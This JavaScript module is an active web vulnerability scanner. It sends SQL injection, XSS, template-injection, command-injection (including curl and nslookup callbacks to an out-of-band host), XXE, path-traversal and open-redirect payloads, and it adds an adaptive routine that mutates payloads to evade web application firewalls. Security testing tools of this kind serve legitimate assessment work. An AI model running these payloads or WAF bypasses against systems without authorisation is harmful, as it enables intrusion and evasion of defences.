// Active vulnerability probe engine.
//
// The reconnaissance layer tells you an endpoint exists; this module is what turns
// "tested" from a claim into a measurement. For one endpoint + one parameter it
// runs a benign baseline, fires class-specific payloads, and decides with
// deterministic oracles:
//
//   sqli            error signatures | boolean response pair | time delay
//   xss-reflected   payload echoed unescaped inside an HTML document
//   ssti            arithmetic template expression evaluated (unique product)
//   cmdi            time delay | out-of-band callback
//   ssrf            out-of-band callback
//   xxe             out-of-band callback (marker / XML body)
//   path-traversal  known file signatures (passwd / win.ini) not in baseline
//   open-redirect   3xx Location pointing at a foreign host
//   cors-misconfig  arbitrary Origin reflected in Access-Control-Allow-Origin
//   security-headers / cookie-flags / verbose-error  passive checks on the baseline
//
// Every oracle is conservative: it prefers a miss over a false positive. The
// caller receives the exact request/response pair so an oracle hit can become a
// confirmed candidate with evidence, or a miss can legitimately mark the
// asset×class coverage cell as tested.
//
// WAF adaptive bypass: when the first round comes back blocked (401/403/406/429/
// 503-ish or a WAF interposition page), the engine retries the payloads with
// encoding / comment / case mutations (payloads.js bypassVariants) and runs the
// same oracle on the mutated responses. A hit through a mutation is reported with
// the transform label, and the defence profile of the host is updated.
import { bypassVariants } from './payloads.js'

const WAF_BLOCK_STATUS = new Set([403, 406, 429, 503])
const WAF_PAGE_SIGS = [
  /attention required!\s*\|\s*cloudflare/i,
  /just a moment/i,
  /access denied/i,
  /request blocked/i,
  /blocked by/i,
  /modsecurity/i,
  /safedog/i,
  /安全狗/i,
  /云锁/i,
  /请求过于频繁/i,
  /too many requests/i,
  /rate limit/i,
  /captcha/i,
  /web application firewall/i,
  /the requested url was rejected/i,
  /waf/i,
]
const WAF_FAMILY = { sqli: 'sql', 'xss-reflected': 'xss', cmdi: 'rce', ssrf: 'ssrf', ssti: 'ssti' }

// 全字符百分号编码：encodeURIComponent 不会编码 ' ( ) * ! ~，对 SQLi/XSS 的引号 payload
// 等于没变——WAF 变体要自己把所有字节都转成 %xx。
function pctEncode(value) {
  return [...Buffer.from(String(value ?? ''), 'utf8')].map((byte) => `%${byte.toString(16).padStart(2, '0')}`).join('')
}

function detectWaf(response) {
  if (response.status === 0) return { blocked: false, waf: '', signature: '' }
  const body = String(response.body ?? '')
  const headerHit = String(response.headers?.['server'] ?? '') + ' ' + String(response.headers?.['cf-ray'] ?? '')
  const bodyHit = WAF_PAGE_SIGS.find((re) => re.test(body))
  const blocked = WAF_BLOCK_STATUS.has(response.status) || bodyHit !== undefined
  if (!blocked) return { blocked: false, waf: '', signature: '' }
  let waf = 'unknown'
  const all = `${body} ${headerHit} ${JSON.stringify(response.headers ?? {})}`
  if (/cloudflare|cf-ray|attention required/i.test(all)) waf = 'cloudflare'
  else if (/modsecurity|crS/i.test(all)) waf = 'modsecurity'
  else if (/safedog|安全狗/i.test(all)) waf = 'safedog'
  else if (/akamai/i.test(all)) waf = 'akamai'
  else if (/360/i.test(all)) waf = '360waf'
  return { blocked: true, waf, signature: String(bodyHit ?? `status ${response.status}`).slice(0, 120) }
}

const HTML_SQL_ERROR = [
  /SQL syntax/i,
  /mysql_fetch/i,
  /You have an error in your SQL syntax/i,
  /ORA-\d{4,5}/,
  /PostgreSQL.*ERROR/i,
  /SQLite.*error/i,
  /sqlite3\.OperationalError/i,
  /SQLSTATE\[/i,
  /Unclosed quotation mark/i,
  /quoted string not properly terminated/i,
  /Incorrect syntax near/i,
  /syntax error at or near/i,
  /unterminated quoted string/i,
  /near ".*": syntax error/i,
]

const PASSWD_SIGS = [/root:x:0:0:/, /root:\*:0:0:/, /daemon:x:1:1:/, /root:x:0:0:[^:]*:/]
const WININI_SIGS = [/\[fonts\]/i, /\[extensions\]/i, /\[mci extensions\]/i]
const STACK_SIGS = [
  /Traceback \(most recent call last\)/,
  /at [A-Za-z0-9_.$]+\([A-Za-z0-9_.]+\.java:\d+\)/,
  /\n\s+at [A-Za-z0-9_.]+\.[A-Za-z0-9_]+ \(.*:\d+:\d+\)/,
  /node_modules\//,
  /System\.NullReferenceException/,
  /Exception in thread/,
  /Stack trace:/i,
  /StackTrace:/i,
]

const SQLI_PAYLOADS = (ctx) => [
  { label: 'error-single-quote', value: "'", oracle: 'sql-error' },
  { label: 'error-double-quote', value: '"', oracle: 'sql-error' },
  { label: 'error-paren', value: ')', oracle: 'sql-error' },
  { label: 'bool-true', value: "' AND '1'='1' -- -", oracle: 'bool-true' },
  { label: 'bool-false', value: "' AND '1'='2' -- -", oracle: 'bool-false' },
  { label: 'time-mysql', value: "' AND SLEEP(3) -- -", oracle: 'time', expectMs: 2200 },
  { label: 'time-pg', value: "'; SELECT pg_sleep(3) -- -", oracle: 'time', expectMs: 2200 },
  { label: 'time-mssql', value: "'; WAITFOR DELAY '0:0:3' -- -", oracle: 'time', expectMs: 2200 },
]

const XSS_PAYLOADS = () => [
  { label: 'script-tag', value: '<script>alert(1)</script>', oracle: 'reflect-html' },
  { label: 'svg-onload', value: '<svg/onload=alert(1)>', oracle: 'reflect-html' },
  { label: 'img-onerror', value: '"><img src=x onerror=alert(1)>', oracle: 'reflect-html' },
]

const SstiCtx = () => {
  const a = 100 + Math.floor(Math.random() * 899)
  const b = 2 + Math.floor(Math.random() * 8)
  return { a, b, expect: String(a * b) }
}

const SSTI_PAYLOADS = (ctx) => {
  const { a, b, expect } = SstiCtx()
  ctx.expect = expect
  return [
    { label: 'jinja-twig', value: `{{${a}*${b}}}`, oracle: 'math', expect },
    { label: 'freemarker', value: `${'${'}${a}*${b}}`, oracle: 'math', expect },
    { label: 'erb-ejs', value: `<%= ${a}*${b} %>`, oracle: 'math', expect },
    { label: 'thymeleaf', value: `*{${a}*${b}}`, oracle: 'math', expect },
    { label: 'ruby-hash', value: `#{${a}*${b}}`, oracle: 'math', expect },
    { label: 'go-template', value: `{{printf "%d" (mul ${a} ${b})}}`, oracle: 'math', expect },
  ]
}

const CMDI_PAYLOADS = (ctx) => [
  { label: 'time-semicolon', value: '; sleep 3', oracle: 'time', expectMs: 2200 },
  { label: 'time-pipe', value: '| sleep 3', oracle: 'time', expectMs: 2200 },
  { label: 'time-subshell', value: '$(sleep 3)', oracle: 'time', expectMs: 2200 },
  { label: 'time-backtick', value: '`sleep 3`', oracle: 'time', expectMs: 2200 },
  ...(ctx.oobUrl
    ? [
        { label: 'oob-semicolon', value: `; curl ${ctx.oobUrl}`, oracle: 'oob' },
        { label: 'oob-subshell', value: `$(curl ${ctx.oobUrl})`, oracle: 'oob' },
        { label: 'oob-dns', value: `; nslookup ${ctx.oobHost}`, oracle: 'oob' },
      ]
    : []),
]

const SSRF_PAYLOADS = (ctx) =>
  ctx.oobUrl

    ? [
        { label: 'oob-url', value: ctx.oobUrl, oracle: 'oob' },
        { label: 'oob-url-scheme-less', value: ctx.oobUrl.replace(/^https?:\/\//, ''), oracle: 'oob' },
        { label: 'oob-url-redirect-style', value: `//${ctx.oobHost}/`, oracle: 'oob' },
      ]
    : []

const XXE_PAYLOADS = (ctx) =>
  ctx.oobUrl
    ? [
        {
          label: 'xxe-http-entity',
          value: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "${ctx.oobUrl}">]><foo>&xxe;</foo>`,
          oracle: 'oob',
          raw: true,
        },
      ]
    : []

const TRAVERSAL_PAYLOADS = () => [
  { label: 'dotdot-unix', value: '../../../../../../etc/passwd', oracle: 'file-read', raw: true },
  { label: 'dotdot-encoded', value: '..%2f..%2f..%2f..%2f..%2fetc%2fpasswd', oracle: 'file-read', raw: true },
  { label: 'abs-passwd', value: '/etc/passwd', oracle: 'file-read', raw: true },
  { label: 'win-ini', value: '..\\..\\..\\..\\windows\\win.ini', oracle: 'file-read', raw: true },
  { label: 'filter-bypass', value: '....//....//....//....//etc/passwd', oracle: 'file-read', raw: true },
  { label: 'double-encoded', value: '..%252f..%252f..%252fetc%252fpasswd', oracle: 'file-read', raw: true },
]

const REDIRECT_PAYLOADS = () => [
  { label: 'slash-slash', value: '//evil.example', oracle: 'redirect', target: 'evil.example' },
  { label: 'https-absolute', value: 'https://evil.example/', oracle: 'redirect', target: 'evil.example' },
  { label: 'backslash', value: '/\\evil.example', oracle: 'redirect', target: 'evil.example' },
  { label: 'scheme-relative-encoded', value: '%2f%2fevil.example', oracle: 'redirect', target: 'evil.example', raw: true },
]

const CORS_ORIGIN = 'https://evil.example'

const CLASS_SPECS = {
  sqli: { label: 'SQL 注入', kind: 'active', payloads: SQLI_PAYLOADS, requires: 'param' },
  'xss-reflected': { label: '反射 XSS', kind: 'active', payloads: XSS_PAYLOADS, requires: 'param' },
  ssti: { label: '模板注入 SSTI', kind: 'active', payloads: SSTI_PAYLOADS, requires: 'param' },
  cmdi: { label: '命令注入', kind: 'active', payloads: CMDI_PAYLOADS, requires: 'param' },
  ssrf: { label: 'SSRF', kind: 'oob', payloads: SSRF_PAYLOADS, requires: 'param' },
  xxe: { label: 'XXE', kind: 'oob', payloads: XXE_PAYLOADS, requires: 'marker' },
  'path-traversal': { label: '路径穿越', kind: 'active', payloads: TRAVERSAL_PAYLOADS, requires: 'param' },
  lfi: { label: '本地文件包含', kind: 'active', payloads: TRAVERSAL_PAYLOADS, requires: 'param' },
  'open-redirect': { label: '开放重定向', kind: 'active', payloads: REDIRECT_PAYLOADS, requires: 'param' },
  'cors-misconfig': {
    label: 'CORS 配置错误',
    kind: 'passive',
    probes: () => [
      { label: 'origin-reflect', value: null, oracle: 'cors', headers: { Origin: CORS_ORIGIN }, origin: CORS_ORIGIN },
    ],
  },
  'security-headers': {
    label: '安全响应头缺失',
    kind: 'passive',
    probes: () => [{ label: 'baseline-headers', value: null, oracle: 'headers' }],
  },
  'cookie-flags': {
    label: 'Cookie 属性缺失',
    kind: 'passive',
    probes: () => [{ label: 'baseline-cookies', value: null, oracle: 'cookies' }],
  },
  'verbose-error': {
    label: '报错栈泄露',
    kind: 'passive',
    probes: () => [{ label: 'verbose-stack', value: "'\"{}[]<>=%", oracle: 'verbose' }],
  },
}

export const PROBE_CLASS_IDS = Object.keys(CLASS_SPECS)

export function listProbeClasses() {
  return Object.entries(CLASS_SPECS).map(([classId, spec]) => ({
    classId,
    label: spec.label,
    kind: spec.kind,
    requires: spec.requires ?? 'none',
    oracles: spec.kind === 'active' || spec.kind === 'oob' ? 'payload + oracle' : 'response inspection',
  }))
}

export function probeSpec(classId) {
  return CLASS_SPECS[classId] ?? null
}

// ── request shaping ──────────────────────────────────────────────────────────

function headerLookup(headers, name) {
  const target = name.toLowerCase()
  for (const [key, value] of Object.entries(headers ?? {})) {
    if (key.toLowerCase() === target) return value
  }
  return undefined
}

function isHtmlResponse(response) {
  const type = String(headerLookup(response.headers, 'content-type') ?? '').toLowerCase()
  if (type.includes('html')) return true
  const body = String(response.body ?? '').toLowerCase()
  return body.includes('<html') || body.includes('<!doctype html') || body.includes('<body')
}

/** 把 query 里的某个参数替换成 payload（raw=true 时不编码，保留 %2f、%00 之类写法）。 */
function setQuery(url, param, value, raw) {
  let parsed
  try {
    parsed = new URL(url)
  } catch {
    return url
  }
  const search = parsed.search.startsWith('?') ? parsed.search.slice(1) : ''
  const parts = search === '' ? [] : search.split('&')
  const encoded = raw ? String(value) : encodeURIComponent(String(value))
  const index = parts.findIndex((part) => {
    try {
      return decodeURIComponent(part.split('=')[0]) === param
    } catch {
      return part.split('=')[0] === param
    }
  })
  if (index >= 0) parts[index] = `${param}=${encoded}`
  else parts.push(`${param}=${encoded}`)
  parsed.search = parts.length === 0 ? '' : `?${parts.join('&')}`
  return parsed.toString()
}

/** 把 body（JSON 对象 / JSON 字符串 / 表单串）里的参数字段替换成 payload。 */
function setBody(body, param, value, raw) {
  if (body === undefined || body === null) return body
  if (typeof body === 'string') {
    const trimmed = body.trim()
    if (trimmed.startsWith('{') || trimmed.startsWith('[')) {
      try {
        const parsed = JSON.parse(trimmed)
        if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) {
          parsed[param] = value
          return JSON.stringify(parsed)
        }
      } catch {
        // not JSON, fall through to form handling
      }
    }
    const parts = body.split('&')
    const index = parts.findIndex((part) => part.split('=')[0] === param)
    const encoded = raw ? String(value) : encodeURIComponent(String(value))
    if (index >= 0) parts[index] = `${param}=${encoded}`
    else parts.push(`${param}=${encoded}`)
    return parts.join('&')
  }
  const clone = { ...body }
  // 支持点号路径 a.b.c
  const segments = String(param).split('.')
  let cursor = clone
  for (let i = 0; i < segments.length - 1; i++) {
    const key = segments[i]
    if (!cursor[key] || typeof cursor[key] !== 'object') cursor[key] = {}
    cursor = cursor[key]
  }
  cursor[segments[segments.length - 1]] = value
  return clone
}

function bodyHasParam(body, param) {
  if (body === undefined || body === null) return false
  if (typeof body === 'string') {
    const trimmed = body.trim()
    if (trimmed.startsWith('{')) {
      try {
        const parsed = JSON.parse(trimmed)
        return parsed && typeof parsed === 'object' && Object.prototype.hasOwnProperty.call(parsed, param.split('.')[0])
      } catch {
        return trimmed.includes(`${param}=`)
      }
    }
    return trimmed.split('&').some((part) => part.split('=')[0] === param)
  }
  return Object.prototype.hasOwnProperty.call(body, param.split('.')[0])
}

function detectWhere(request) {
  if (request.where) return request.where
  const marker = request.marker ?? '{{INJ}}'
  if (String(request.url ?? '').includes(marker)) return 'marker'
  if (typeof request.body === 'string' && request.body.includes(marker)) return 'marker'
  if (request.param && bodyHasParam(request.body, request.param)) return 'body'
  return 'query'
}

function prepareRequest(request) {
  const headers = { 'user-agent': 'artex-ops-probe/1.0', ...(request.headers ?? {}) }
  let body = request.body
  if (body !== undefined && typeof body === 'object') {
    if (!headerLookup(headers, 'content-type')) headers['content-type'] = 'application/json'
    body = JSON.stringify(body)
  }
  return {
    method: String(request.method ?? 'GET').toUpperCase(),
    url: String(request.url ?? ''),
    headers,
    body,
  }
}

function applyProbe(base, where, request, probe) {
  const marker = request.marker ?? '{{INJ}}'
  const raw = probe.raw === true
  let url = base.url
  let body = base.body
  if (probe.value !== null && probe.value !== undefined) {
    if (where === 'marker') {
      const inserted = raw ? String(probe.value) : encodeURIComponent(String(probe.value))
      url = url.split(marker).join(inserted)
      if (typeof body === 'string') body = body.split(marker).join(inserted)
      else if (body !== undefined) body = JSON.stringify(body).split(marker).join(inserted)
    } else if (where === 'body') {
      body = setBody(body, request.param, probe.value, raw)
    } else {
      url = setQuery(url, request.param, probe.value, raw)
    }
  }
  return { ...base, url, body }
}

function headersObject(response) {
  const out = {}
  for (const [key, value] of response.headers.entries()) out[key.toLowerCase()] = value
  return out
}

async function send(prepared, timeoutMs) {
  const started = performance.now()
  try {
    const response = await fetch(prepared.url, {
      method: prepared.method,
      headers: prepared.headers,
      body: prepared.method === 'GET' || prepared.method === 'HEAD' ? undefined : prepared.body,
      redirect: 'manual',
      signal: AbortSignal.timeout(timeoutMs),
    })
    const text = await response.text()
    const ms = Math.round(performance.now() - started)
    const setCookie = typeof response.headers.getSetCookie === 'function' ? response.headers.getSetCookie() : []
    return {
      status: response.status,
      ms,
      headers: headersObject(response),
      setCookie,
      body: text.length > 60000 ? `${text.slice(0, 60000)}…` : text,
      bytes: text.length,
    }
  } catch (error) {
    return {
      status: 0,
      ms: Math.round(performance.now() - started),
      headers: {},
      setCookie: [],
      body: '',
      bytes: 0,
      error: String(error?.message ?? error),
    }
  }
}

// ── oracles ─────────────────────────────────────────────────────────────────

const norm = (text) => String(text ?? '').replace(/\d+/g, '#').replace(/\s+/g, ' ').trim()

function anyMatch(text, patterns) {
  return patterns.find((pattern) => pattern.test(text))?.toString() ?? ''
}

function evaluate(spec, ctx) {
  const { classId, baseline, results, request, probeMeta } = ctx
  const hits = []
  const push = (result, oracle, detail) => {
    hits.push({
      label: result.label,
      payload: result.value,
      oracle,
      detail: String(detail).slice(0, 400),
      status: result.response.status,
      ms: result.response.ms,
      request: result.request,
      responseSnippet: String(result.response.body ?? '').slice(0, 400),
    })
  }
  const byLabel = (label) => results.find((item) => item.label === label)

  for (const result of results) {
    const probe = result.probe
    const response = result.response
    switch (probe.oracle) {
      case 'sql-error':
      case 'verbose': {
        const patterns = probe.oracle === 'sql-error' ? HTML_SQL_ERROR : STACK_SIGS
        const hit = anyMatch(String(response.body ?? ''), patterns)
        if (hit) push(result, probe.oracle, `响应命中 ${hit}（status ${response.status}）`)
        break
      }
      case 'bool-true':
      case 'bool-false':
        // 成对判定，在循环外处理
        break
      case 'time': {
        if (response.ms >= (probe.expectMs ?? 2200) && baseline.ms < 1200) {
          push(result, 'time', `响应耗时 ${response.ms}ms（基线 ${baseline.ms}ms，阈值 ${probe.expectMs ?? 2200}ms）`)
        }
        break
      }
      case 'reflect-html': {
        const value = String(probe.value ?? '')
        if (value !== '' && String(response.body ?? '').includes(value) && isHtmlResponse(response)) {
          push(result, 'reflect-html', `payload 未编码地出现在 HTML 响应中（status ${response.status}）`)
        }
        break
      }
      case 'math': {
        const expect = String(probe.expect ?? '')
        const body = String(response.body ?? '')
        if (expect !== '' && body.includes(expect) && !String(baseline.body ?? '').includes(expect)) {
          push(result, 'math', `模板表达式求值结果 ${expect} 出现在响应中`)
        }
        break
      }
      case 'file-read': {
        const hit = anyMatch(String(response.body ?? ''), [...PASSWD_SIGS, ...WININI_SIGS])
        if (hit) push(result, 'file-read', `响应命中文件签名 ${hit}`)
        break
      }
      case 'redirect': {
        const location = String(response.headers.location ?? '')
        if (response.status >= 300 && response.status < 400 && location.toLowerCase().includes(probe.target)) {
          push(result, 'redirect', `3xx Location: ${location}`)
        }
        break
      }
      case 'cors': {
        const acao = String(response.headers['access-control-allow-origin'] ?? '')
        const acac = String(response.headers['access-control-allow-credentials'] ?? '').toLowerCase()
        if (acao === probe.origin || (acao === '*' && acac === 'true')) {
          push(result, 'cors', `ACAO=${acao} ACAC=${acac || '(无)'}（回显任意 Origin）`)
        }
        break
      }
      case 'headers': {
        const missing = []
        const has = (name) => headerLookup(response.headers, name) !== undefined
        if (!has('x-content-type-options')) missing.push('x-content-type-options')
        if (!has('x-frame-options') && !String(headerLookup(response.headers, 'content-security-policy') ?? '').includes('frame-ancestors')) missing.push('x-frame-options')
        if (!has('content-security-policy')) missing.push('content-security-policy')
        if (!has('referrer-policy')) missing.push('referrer-policy')
        if (String(request.url ?? '').startsWith('https://') && !has('strict-transport-security')) missing.push('strict-transport-security')
        if (missing.length > 0) {
          hits.push({ label: 'missing-security-headers', payload: null, oracle: 'headers', detail: `缺失: ${missing.join(', ')}`, status: response.status, ms: response.ms, request: result.request, responseSnippet: '' })
        }
        break
      }
      case 'cookies': {
        const cookies = response.setCookie ?? []
        const bad = []
        for (const cookie of cookies) {
          const name = String(cookie).split('=')[0]
          const lower = String(cookie).toLowerCase()
          if (!lower.includes('httponly')) bad.push(`${name}: 无 HttpOnly`)
          if (!lower.includes('secure')) bad.push(`${name}: 无 Secure`)
          if (!lower.includes('samesite')) bad.push(`${name}: 无 SameSite`)
        }
        if (bad.length > 0) {
          hits.push({ label: 'cookie-flags-missing', payload: null, oracle: 'cookies', detail: bad.join('; '), status: response.status, ms: response.ms, request: result.request, responseSnippet: (response.setCookie ?? []).join('\n').slice(0, 300) })
        }
        break
      }
      case 'oob':
        // 回连由调用方在发送后轮询 OOB 监听判定
        break
      default:
        break
    }
  }

  // SQL 布尔对：true 与基线一致、false 与基线明显不同 → 注入生效
  if (classId === 'sqli') {
    const t = byLabel('bool-true')
    const f = byLabel('bool-false')
    if (t && f && baseline.status !== 0) {
      const base = norm(baseline.body)
      const tNorm = norm(t.response.body)
      const fNorm = norm(f.response.body)
      if (tNorm === base && fNorm !== base) {
        hits.push({
          label: 'bool-pair',
          payload: `${t.value}  vs  ${f.value}`,
          oracle: 'bool-pair',
          detail: `true 响应与基线归一后一致，false 不一致（len ${t.response.bytes}/${f.response.bytes}）`,
          status: t.response.status,
          ms: t.response.ms,
          request: t.request,
          responseSnippet: String(f.response.body ?? '').slice(0, 300),
        })
      }
    }
  }

  return hits
}

/**
 * 对一条请求执行某类探针。
 * @returns {{classId:string,label:string,baseline:object,results:object[],hits:object[],verdict:'hit'|'miss',oob:boolean}}
 */
export async function runClassProbe({ classId, request, oobUrl = '', oobHost = '', timeoutMs = 9000, bypass = true, waf = '' } = {}) {
  const spec = CLASS_SPECS[classId]
  if (!spec) throw new Error(`unknown probe class ${JSON.stringify(classId)}; known: ${PROBE_CLASS_IDS.join(', ')}`)

  const base = prepareRequest(request)
  const where = detectWhere(request)
  const ctx = { oobUrl, oobHost }

  if (request.param) {
    // param 模式必须先确认请求里有这个参数或其可用于 query/body
    if (where === 'marker' && !(String(base.url).includes(request.marker ?? '{{INJ}}') || String(base.body ?? '').includes(request.marker ?? '{{INJ}}'))) {
      throw new Error(`pt_probe: where=marker 但 url/body 里找不到 ${request.marker ?? '{{INJ}}'}`)
    }
  }

  // 被动类：只发一次基线（带 class 自带的 probes）
  if (spec.kind === 'passive') {
    const baseline = await send(base, timeoutMs)
    const results = []
    for (const probe of spec.probes()) {
      const prepared = probe.headers
        ? { ...base, headers: { ...base.headers, ...probe.headers } }
        : base
      const response = probe.value === null || probe.value === undefined ? baseline : await send(applyProbe(base, where, request, probe), timeoutMs)
      results.push({ label: probe.label, probe, value: probe.value, request: prepared, response })
    }
    const hits = evaluate(spec, { classId, baseline, results, request, probeMeta: {} })
    return { classId, label: spec.label, baseline, results: results.map(stripResult), hits, verdict: hits.length > 0 ? 'hit' : 'miss' }
  }

  if (!request.param && where !== 'marker') {
    throw new Error(`pt_probe: class ${classId} 需要一个可注入参数（param）或 url/body 中的 {{INJ}} 标记`)
  }

  const probes = spec.payloads ? spec.payloads(ctx) : spec.probes()
  if (probes.length === 0) {
    throw new Error(`pt_probe: class ${classId} 需要带外探测点（oob=true 或先 pt_oob_new）`)
  }

  const baseline = await send(base, timeoutMs)
  const results = []
  for (const probe of probes) {
    const prepared = applyProbe(base, where, request, probe)
    const response = await send(prepared, timeoutMs)
    results.push({ label: probe.label, probe, value: probe.value, request: prepared, response })
  }

  // WAF 自适应绕过：首轮被拦（40x/429/503 或 WAF 拦截页）时，用编码/注释/大小写变体重发，
  // 同一套 oracle 再判一次。命中打上 bypass 标签，并回报用了哪个变换。
  let bypassInfo = { detected: false, waf: '', signature: '', attempted: 0, transforms: [], hits: 0 }
  if (bypass !== false && results.length > 0) {
    const verdicts = results.map((item) => detectWaf(item.response))
    const blocked = verdicts.filter((item) => item.blocked)
    if (blocked.length > 0) {
      const name = waf !== '' ? waf : blocked[0].waf
      bypassInfo.detected = true
      bypassInfo.waf = name
      bypassInfo.signature = blocked[0].signature
      const family = WAF_FAMILY[classId] ?? ''
      const derived = []
      for (const result of results.slice(0, 5)) {
        const original = result.probe
        const value = result.value
        if (typeof value !== 'string' || value === '' || value.includes(oobUrl && oobUrl !== '' ? oobUrl : '\u0000')) continue
        let variants = []
        if (family !== '') {
          try {
            const matrix = bypassVariants({ family, base: value, waf: name })
            const encoded = [
              { label: 'percent-encode', payload: pctEncode(value) },
              { label: 'double-percent-encode', payload: pctEncode(pctEncode(value)) },
            ]
            variants = [...encoded, ...(matrix.variants ?? [])]
              .filter((item) => item.payload !== value && item.payload !== '')
              .slice(0, 4)
              .map((item) => ({ label: item.label, payload: item.payload }))
          } catch {}
        } else {
          variants = [
            { label: 'urlencode', payload: encodeURIComponent(value) },
            { label: 'double-urlencode', payload: encodeURIComponent(encodeURIComponent(value)) },
          ].filter((item) => item.payload !== value)
        }
        for (const variant of variants) {
          derived.push({
            original,
            label: `${result.label}~${variant.label}`,
            value: variant.payload,
            transform: variant.label,
          })
        }
      }
      const limited = derived.slice(0, 8)
      for (const item of limited) {
        const mutated = { ...item.original, label: item.label, value: item.value, raw: true }
        const prepared = applyProbe(base, where, request, mutated)
        const response = await send(prepared, timeoutMs)
        results.push({ label: item.label, probe: mutated, value: item.value, request: prepared, response, bypassOf: item.original.label, transform: item.transform })
      }
      bypassInfo.attempted = limited.length
      bypassInfo.transforms = [...new Set(limited.map((item) => item.transform))]
    }
  }

  const hits = evaluate(spec, { classId, baseline, results, request, probeMeta: {} })
  bypassInfo.hits = hits.filter((hit) => String(hit.label).includes('~')).length
  return {
    classId,
    label: spec.label,
    baseline: stripResult({ request: base, response: baseline }),
    results: results.map(stripResult),
    hits,
    verdict: hits.length > 0 ? 'hit' : 'miss',
    bypass: bypassInfo,
  }
}

function stripResult({ label, probe, value, request, response }) {
  return {
    label,
    value,
    oracle: probe?.oracle ?? '',
    request: { method: request.method, url: request.url, body: request.body ?? null },
    response: {
      status: response.status,
      ms: response.ms,
      bytes: response.bytes,
      headers: response.headers,
      bodySnippet: String(response.body ?? '').slice(0, 500),
      error: response.error ?? '',
    },
  }
}

/** 把一次 hit / 探针结果压成用来写证据与候选的文本。 */
export function describeHit(hit) {
  const req = hit.request
  return [
    `oracle=${hit.oracle} label=${hit.label}`,
    `payload=${hit.payload}`,
    `detail=${hit.detail}`,
    `request=${req.method} ${req.url}${req.body ? ` body=${String(req.body).slice(0, 200)}` : ''}`,
    `response(status ${hit.status}, ${hit.ms}ms)=${String(hit.responseSnippet ?? '').replace(/\s+/g, ' ').slice(0, 240)}`,
  ].join('\n')
}
